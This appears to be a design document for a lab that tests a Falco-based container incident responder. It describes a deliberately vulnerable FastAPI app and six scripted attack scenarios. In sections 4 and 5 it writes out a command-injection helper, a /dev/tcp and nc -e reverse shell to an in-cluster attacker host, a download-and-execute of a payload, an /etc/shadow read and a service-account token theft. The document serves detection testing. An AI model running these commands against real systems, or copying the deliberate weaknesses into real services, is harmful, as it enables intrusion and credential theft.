# Attack Scenarios

Version 0.1 (draft). Implements FR-LAB-01..04 and supports G1/G2.

> All attack activity runs inside the lab cluster against lab targets. Listeners, payload servers and the fake mining pool run in namespace `attacker`. No script references a public IP, the host, or any system outside the cluster.

## 1. Lab target: vulnerable-app

**INTENTIONALLY VULNERABLE, LAB ONLY.** The banner appears in the app's root response, its README, the image label `org.opencontainers.image.description`, and the Deployment annotation.

| Property | Value | Why |
|---|---|---|
| Framework | Small FastAPI app (`apps/vulnerable-app`) | Same language as the responder; a realistic Python web service. |
| Entry point | `GET /api/diagnostics?host=<value>` runs `ping -c 1 <value>` through `subprocess.run(..., shell=True)` | Classic command injection (CWE-78). `;`, `&&`, `$( )` all work. |
| Exposure | `ClusterIP` Service only; local access through `kubectl port-forward` | Never reachable from outside the VM. |
| Runs as | root (UID 0) | Needed so scenario 2 can actually read `/etc/shadow`. Falco's open-read rules fire on successful opens. |
| Root filesystem | writable; **no** `emptyDir` on `/tmp` | "Drop and execute new binary" relies on the file being in the container's overlay upper layer. An `emptyDir` on `/tmp` would hide scenario 4 from that rule. |
| ServiceAccount token | `automountServiceAccountToken: true`, SA with a read-only Role in `vuln-app` | Gives scenario 5 something to find. Documented as a deliberate weakness. |
| Tools in image | `bash`, `curl`, `iputils-ping`, `netcat-traditional` (D-06) | `bash` for `/dev/tcp` reverse shell; `nc -e` only exists in the traditional netcat build and is needed if the Netcat RCE rule should fire too. |
| Labels | `app.kubernetes.io/name: vulnerable-app` | Used by Service, ReplicaSet and an example allow-NetworkPolicy (see TC-ISO-03). |

Deliberate weaknesses are listed in the app's README: command injection, root user, writable root filesystem, mounted SA token, extra tools in the image.

## 2. Rule priorities

Priority values are **not written here on purpose**. The brief requires them to come from the installed rules file. After installing Falco, record them with:

```bash
kubectl -n falco exec ds/falco -c falco -- \
  grep -A 30 -E '^- rule: (Terminal shell in container|Read sensitive file untrusted|Redirect STDOUT/STDIN to Network Connection in Container|Netcat Remote Code Execution in Container|Drop and execute new binary in container|Contact K8S API Server From Container|Search Private Keys or Passwords)$' \
  /etc/falco/falco_rules.yaml | grep -E '^- rule:|^  priority:'
```

(`VERIFY` the container name and rules file path in the 0.45.x chart.) Copy the output into the table below and into the README MITRE table.

Observed on the lab (Falco 0.45.2) on 2026-11-21. "Falco tag" is the MITRE tag Falco ships on the rule, which sometimes differs from the scenario's technique in section 4; both are kept.

| Rule | Priority (installed) | Falco tag | Scenario |
|---|---|---|---|
| Terminal shell in container | Notice | T1059 | 1 |
| Read sensitive file untrusted | Warning | T1555 | 2 |
| Redirect STDOUT/STDIN to Network Connection in Container | Notice | T1059 | 3 |
| Netcat Remote Code Execution in Container | not triggered (scenario 3 uses `/dev/tcp`, not `nc -e`) | n/a | 3 (variant) |
| Drop and execute new binary in container | Critical | TA0003 | 4 |
| Contact K8S API Server From Container | Notice | T1565 | 5 |
| Search Private Keys or Passwords | not triggered (scenario 2 reads `/etc/shadow` only) | n/a | 2 (alt) |
| Kestrel Outbound Connection to Mining Pool Port | Critical (custom, confirmed PASS 2026-11-21) | T1496 | 6 |

All five triggered rules carry `k8s.ns.name`, `k8s.pod.name` and `container.id` in `output_fields`, confirming R-03 is mitigated.

## 3. Kubernetes context in Falco output

The responder needs `k8s.ns.name`, `k8s.pod.name` and `container.id` in `output_fields`. The brief notes these appear "according to the rule's output". Not every stable rule's output necessarily includes the k8s fields. Two checks before relying on it:

1. Inspect each rule's `output:` line in the installed file.
2. If any rule lacks the fields, configure Falco to append them to every syscall rule's output (the `append_output` setting in `falco.yaml`, exposed through the chart; `VERIFY` exact key in the 0.45.x chart and config reference).

Without this, the responder ignores the event with `missing_pod_context`, which is safe but defeats the scenario. This is risk R-03 in [risks-and-open-questions.md](risks-and-open-questions.md).

## 4. Scenario index

| # | Scenario | MITRE ATT&CK | Detection rule | Policy rule | Actions | Command |
|---|---|---|---|---|---|---|
| 1 | Interactive shell in container | T1609 | Terminal shell in container | `shell-in-container` | label, notify | `make attack-1` |
| 2 | Read `/etc/shadow` via command injection | T1003.008 | Read sensitive file untrusted | `sensitive-file-read` | label, isolate, collect_evidence, notify | `make attack-2` |
| 3 | Reverse shell to listener in `attacker` | T1059 | Redirect STDOUT/STDIN to Network Connection in Container; Netcat RCE (optional) | `reverse-shell` | label, isolate, collect_evidence, terminate, notify | `make attack-3` |
| 4 | Download binary to `/tmp` and run it | T1105 | Drop and execute new binary in container | `container-drift` | label, isolate, collect_evidence, terminate, notify | `make attack-4` |
| 5 | Kubernetes API recon with SA token | T1613, T1552.007 | Contact K8S API Server From Container | `k8s-api-recon` | label, isolate, collect_evidence, notify | `make attack-5` |
| 6 | Connection to local "mining pool" | T1496 | Kestrel Outbound Connection to Mining Pool Port (custom) | `crypto-mining` | label, isolate, collect_evidence, terminate, notify | `make attack-6` |
| all | Run 1..6 in sequence, waiting for each response | | | | | `make attack-all` |

Each script:

- prints and logs `attack_start_ns` (from `date +%s%N`) before the first malicious step, used for detection latency;
- waits for the expected Kestrel Event on the pod (or times out after 60 s);
- prints a PASS/FAIL line per expected action;
- recreates the vulnerable-app Deployment pod if the previous scenario terminated it (`kubectl rollout status`).

Common helper: `inject '<cmd>'` sends `curl -s "http://vulnerable-app.vuln-app.svc/api/diagnostics?host=127.0.0.1;<urlencoded cmd>"` from the attacker runner pod with `kubectl -n attacker exec deploy/attacker -- ...`.

## 5. Scenarios in detail

### Scenario 1: Interactive shell (T1609)

- **Story:** someone with cluster access opens a shell in the app container. Could be an admin, could be stolen credentials.
- **Steps:** `kubectl -n vuln-app exec -it <pod> -- bash -c 'id; hostname'`, wrapped in `winpty` on Git Bash to provide a PTY.
- **Why it fires:** the rule needs a shell, a TTY (`proc.tty != 0`), AND the shell spawned directly by the container runtime (`container_entrypoint`, parent `containerd-shim`). Confirmed on the lab 2026-11-21. Command injection (no TTY) does not trigger it, and nesting the shell under `script` fails `container_entrypoint` because the parent becomes `script` (investigated in S1-09; this is why the script uses `kubectl exec -it`, not `script -qc`).
- **Expected response:** labels `kestrel.io/flagged=true`, annotations set; Discord summary. No quarantine label, no NetworkPolicy change, pod keeps running.
- **Pass:** pod Ready and unchanged except label/annotations; no `KestrelIsolated` Event.
- **Note:** this is the only scenario run from outside a pod (kubectl from the operator shell), because the technique itself is the Kubernetes exec API.

### Scenario 2: Read /etc/shadow (T1003.008)

- **Steps:** `inject 'cat /etc/shadow'`.
- **Expected detection:** Read sensitive file untrusted (the parent is the app's Python process via `sh`; `VERIFY` it is not covered by an exception macro in the installed rules).
- **Expected response:** flagged, quarantine label, detached labels, quarantine NetworkPolicy present, evidence directory with manifest, Discord summary. Pod still running.
- **Pass:** `curl` to the Service from the attacker pod now fails (pod has no Service endpoints and no ingress); evidence `sha256sum -c` passes.

### Scenario 3: Reverse shell (T1059)

- **Setup:** attacker pod runs a listener on TCP **9001** (`nc -lvkp 9001` or `socat`). Port 4444 is deliberately avoided because scenario 6 treats 4444 as a mining pool port, and overlap would make one attack trigger two policies.
- **Steps:** `inject 'bash -c "bash -i >& /dev/tcp/attacker.attacker.svc/9001 0>&1"'`, then the script sends `id` and `hostname` through the listener to prove the session is live.
- **Expected detection:** Redirect STDOUT/STDIN to Network Connection in Container. With `netcat-traditional` installed, a second variant `nc -e /bin/sh attacker.attacker.svc 9001` covers Netcat RCE.
- **Expected response:** full chain, ending with pod deleted (UID precondition) and a fresh pod from the ReplicaSet.
- **Pass:** evidence written before `KestrelTerminated` (compare file mtimes and Event timestamps); listener session ends.
- **TC-ISO-02 (established connection test):** run this scenario with a policy override that stops after `isolate` (no `terminate`). After `KestrelIsolated`, send a command through the existing session.
  - **Hypothesis:** the session survives, because kube-router's iptables rules typically accept `ESTABLISHED,RELATED` traffic before policy chains (conntrack). New connections are blocked.
  - **[REAL DATA] S3-08 (2026-11-22, k3s v1.37.2): the session survives.** A pod holding an open TCP connection to a peer kept delivering data over it after the `kestrel-quarantine` policy and label were applied, while new connections (both directions) were refused. Confirmed by sending messages post-isolation and reading them on the peer. Recorded in the responder README limitations (`deploy/kestrel/README.md`). Node-level `iptables-save` capture needs host access and was not taken; the behavioural result is conclusive. Because the session survives, high-confidence policies end with `terminate`.

### Scenario 4: Drop and execute (T1105)

- **Setup:** attacker pod serves a benign static binary over HTTP on port 8000 (for example a statically linked program that prints `kestrel-drift-test` and exits). The binary is not present in the vulnerable-app image.
- **Steps:** `inject 'curl -so /tmp/payload http://attacker.attacker.svc:8000/payload && chmod +x /tmp/payload && /tmp/payload'`.
- **Expected detection:** Drop and execute new binary in container (executable in the overlay upper layer).
- **Expected response:** full chain.
- **Pass:** evidence directory exists before `KestrelTerminated`, and `falco-event.json` names the dropped executable and its command line. The binary itself is not copied: that needs `pods/exec`, which RBAC does not grant (D-11). v1 records only what the API exposes; in-container capture is part of the ephemeral-container stretch goal.

### Scenario 5: Kubernetes API recon (T1613, T1552.007)

- **Steps:** `inject 'TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token); curl -sk -H "Authorization: Bearer $TOKEN" https://kubernetes.default.svc/api/v1/namespaces/vuln-app/pods'`.
- **Expected detection:** Contact K8S API Server From Container. The rule identifies the API server by name or IP; `VERIFY` it fires on k3s where the service IP is `10.43.0.1` (risk R-02).
- **Expected response:** label, isolate, evidence, notify. Pod kept for investigation.
- **Recommendation shown in Discord and runbook:** set `automountServiceAccountToken: false` on workloads that do not call the API.

### Scenario 6: Mining pool connection (T1496)

- **Setup:** attacker pod listens on 3333 and 4444 as a fake pool (accepts and holds the connection, sends nothing meaningful).
- **Steps:** `inject 'python3 -c "import socket,time; s=socket.create_connection((\"attacker.attacker.svc\",3333)); time.sleep(30)"'`. Plain connect, no stdin/stdout redirection, so the reverse shell rule does not also fire.
- **Expected detection:** custom rule below.
- **Expected response:** label, isolate (cuts egress for new connections), evidence, terminate, notify.

The rule lives in [../infra/falco/rules/kestrel_rules.yaml](../infra/falco/rules/kestrel_rules.yaml) and is loaded via the chart's `customRules` (lab-setup section 3.2). It was validated with the Falco 0.45.2 binary (`falco --validate`) on 2026-11-21.

Design note: it does **not** use the upstream `outbound` macro. That macro, and the upstream sandbox miner rule, exclude RFC 1918 addresses and require a known miner domain. The lab's fake pool is an in-cluster Service (`10.43.0.0/16`, RFC 1918) with no domain, so those would never match. The rule keys on the destination port (`fd.sport`) alone, scoped to containers over TCP. An earlier draft used `evt.dir = <`; Falco flags that as deprecated (enter events were dropped), so it was removed.

## 6. Additional test cases

| ID | Purpose | Steps | Expected |
|---|---|---|---|
| TC-ISO-01 | Isolation blocks new connections | After scenario 2, from attacker pod `curl` the pod IP directly; from the pod `curl` the attacker service. | Both fail. **[REAL DATA] S3-08 (2026-11-22, k3s v1.37.2): PASS — with the `kestrel-quarantine` policy and the quarantine label applied, new TCP to the pod and from the pod both returned "connection refused" (blocked both directions).** |
| TC-ISO-02 | Established connections | See scenario 3. | Documented result. **[REAL DATA] S3-08 (2026-11-22): established connection SURVIVES. A pod holding an open TCP connection kept sending over it after the quarantine policy and label were applied (peer received messages posted post-isolation), while new connections were refused. kube-router accepts `ESTABLISHED,RELATED` via conntrack before the policy chains. This is the argument for ending high-confidence policies with `terminate`.** |
| TC-ISO-03 | Residual allow policy | Pre-create `allow-all-ingress` (`podSelector: {}`, ingress from anywhere) in `vuln-app`; run scenario 2. | `isolate` result `partial`, Event `KestrelIsolationPartial` naming the policy, Discord says partial. **[REAL DATA] S3-08 (2026-11-22): additive semantics confirmed at the network level — with `allow-all-ingress` present, ingress to the quarantined pod was TCP-open again (egress stayed blocked); removing it restored the block. This is why the responder reports `partial` when a residual allow policy selects the pod (ADR-0005). The responder's detection logic is unit-tested in `test_isolate_live`.** |
| TC-SAF-01 | Protected namespace | Run a shell rule trigger in a pod in `monitoring` (or post a synthetic event). | Audit `protected_namespace`; no write to that namespace. |
| TC-SAF-02 | Event flood | Post 200 synthetic events for distinct pods in 10 s. | At most `capacity` + refill incidents act; rest `rate_limited`. |
| TC-SAF-03 | Dry-run is inert | Dry-run on; run scenario 4. | No `resourceVersion` change in `vuln-app`; no files under `/evidence`. |
| TC-SAF-04 | Dedup | Repeat scenario 2 command 5 times in 10 s. | One incident, four deduplicated. |
| TC-SAF-05 | Spoofed webhook | POST without token, with wrong token, with oversize body. | `401`, `401`, `413`; counters increase. |
| TC-SAF-06 | Stale event | Post a synthetic event naming a pod that exists but a `container.id` not in it. | `container_mismatch`, no action. |

**Harness (S3-10):** [`attacks/tc-saf.sh`](../attacks/tc-saf.sh) drives TC-SAF-01, -02, -04, -05 and -06 by posting synthetic Falco events straight to the responder webhook (port-forwarded) and asserting the `/metrics` counter deltas (`events_ignored{reason}`, `events_deduplicated`, webhook status codes). It needs the responder deployed (`deploy/kestrel`) and `KESTREL_WEBHOOK_TOKEN` set. TC-SAF-03 (dry-run inert) is a full scenario: run `EXPECT_RESPONSE=0 ./attack-4.sh` under the shipped dry-run policy and confirm no evidence files on the PVC and no pod change. The safety logic itself is unit-tested (`test_safety`, `test_dedup`, `test_ratelimit`, `test_processor`, `test_webhook`); the harness is the end-to-end confirmation once the responder runs in the lab.

**[REAL DATA] 2026-11-22** — responder deployed from `deploy/kestrel` on the lab k3s, `tc-saf.sh` all green against the live `/metrics`:

| Case | Observed |
| --- | --- |
| TC-SAF-01 Protected namespace | `events_ignored{reason="protected_namespace"}` +1, no action |
| TC-SAF-02 Event flood | 200 posted, `events_ignored{reason="rate_limited"}` +189 (capacity 10 + refill acted, rest limited) |
| TC-SAF-04 Dedup | 5 identical `(rule, ns, pod)`, `events_deduplicated{rule}` +4 (one processed) |
| TC-SAF-05 Spoofed webhook | `401` (no token), `401` (wrong token), `413` (≈200 KB body, over the 64 KB limit) |
| TC-SAF-06 Stale event | pod exists, `container.id` absent → `events_ignored{reason="container_mismatch"}` +1, no action |

The first run surfaced two harness-only bugs (the responder behaved correctly throughout): the oversize body tripped the Git Bash argv limit when passed as an argument (now streamed from a file), and the metric reader split the Prometheus line on whitespace so a label value with spaces (`rule="Read sensitive file untrusted"`) pushed the value off column 2 (now reads the last field). TC-SAF-03 was confirmed separately via `EXPECT_RESPONSE=0 ./attack-4.sh` under the shipped dry-run policy.
